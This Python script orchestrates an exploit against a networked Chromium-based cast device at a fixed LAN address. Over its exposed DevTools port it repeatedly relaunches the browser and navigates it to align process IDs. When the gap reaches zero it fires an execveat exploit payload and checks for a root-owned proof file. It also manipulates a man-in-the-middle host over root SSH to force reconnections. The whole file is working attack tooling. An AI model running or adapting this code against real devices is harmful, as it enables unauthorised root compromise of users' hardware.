#!/usr/bin/env python3
"""Two-phase alignment loop.

Phase A (gap > 70): STOP+LAUNCH  (dgap ~13-30, fast descent)
Phase B (gap <= 70): nav-only    (dgap ~4-11, fine control)
Fire exploit_execveat_final.js the instant gap==0.
"""
import subprocess, re, json, time, sys
IP='192.168.9.96'
FINAL='/tmp/exploit_execveat_final.js'
RECV='https://cast.001060.xyz/receiver.html'
def run(cmd,t=40):
    try: return subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_ok(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs(n=5):
    for _ in range(n):
        out=run("timeout 12 node /tmp/getprocessinfo.mjs",13)
        try:
            j=json.loads(out.strip().splitlines()[-1])
            if j: return j
        except Exception: pass
        time.sleep(0.25)
    return None
def innerP(n=14):
    for _ in range(n):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)',out)
        if m: return int(m.group(1))>>16
        time.sleep(0.2)
    return None
def nav(u): return run("timeout 20 node /tmp/lstmp.mjs '%s' >/dev/null 2>&1"%u,21)
def relaunch():
    run('timeout 30 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',32)
    for _ in range(20):
        time.sleep(0.6)
        if cdp_ok(): return True
    return False
def recover():
    print('  [recover]',flush=True)
    run('ssh -o BatchMode=yes -o ConnectTimeout=8 root@192.168.9.72 \'L=/home/tkiethuynh/mitm/mitm.log; n0=$(grep -c FAIL_CONN $L); touch /home/tkiethuynh/mitm/fail_conn; for i in $(seq 1 20); do sleep 2; n=$(grep -c FAIL_CONN $L); [ $((n-n0)) -ge 4 ] && break; done; sleep 2; rm -f /home/tkiethuynh/mitm/fail_conn\' >/dev/null 2>&1',70)
    return relaunch()
def proof():
    out=run("timeout 18 node /tmp/list_dir2.mjs 'file:///data/' 1300 noback",19)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return [n for n in d['names'] if n=='root_id']
    except Exception: return None
def fire():
    return run('timeout 25 node /tmp/cdp_eval.mjs "$(cat %s)"'%FINAL,26).strip()[-220:]
def cycle(phase):
    b=procs()
    if not b: return None
    ids={x['id'] for x in b if x['type']=='renderer'}
    if phase=='A':
        if not relaunch(): return 'lost'
    else:
        nav('file:///tmp/')
    P=innerP()
    s=procs()
    if not s or P is None: return None
    new=[x['id'] for x in s if x['type']=='renderer' and x['id'] not in ids]
    if not new: return None
    G=max(new)
    return {'P':P,'G':G,'gap':(P-G)%4096,'phase':phase}
if __name__=='__main__':
    budget=float(sys.argv[1]) if len(sys.argv)>1 else 3000
    end=time.time()+budget
    if not cdp_ok() and not recover(): print('no cdp'); sys.exit(1)
    nav(RECV)
    cyc=0; best=9999
    while time.time()<end:
        if not cdp_ok():
            if not recover(): print('lost, exiting'); sys.exit(1)
            nav(RECV)
        phase='A' if best>70 else 'B'
        cyc+=1
        r=cycle(phase)
        if r=='lost':
            if not recover(): print('lost2'); sys.exit(1)
            nav(RECV); continue
        if not r:
            print('c%d measure fail'%cyc,flush=True)
            nav(RECV); continue
        gap=r['gap']
        if gap<best: best=gap
        print('c%d %s P=%d G=%d gap=%d best=%d'%(cyc,phase,r['P'],r['G'],gap,best),flush=True)
        if gap==0:
            print('*** ALIGNED -> FIRING ***',flush=True)
            out=fire(); print('fire:',out,flush=True)
            time.sleep(6)
            p=proof(); print('proof /data/root_id:',p,flush=True)
            json.dump({'P':r['P'],'G':r['G'],'fire':out,'proof':p},open('/tmp/hit.json','w'))
            sys.exit(0 if p else 3)
        nav(RECV)
    print('budget done cycles=%d best=%d'%(cyc,best))
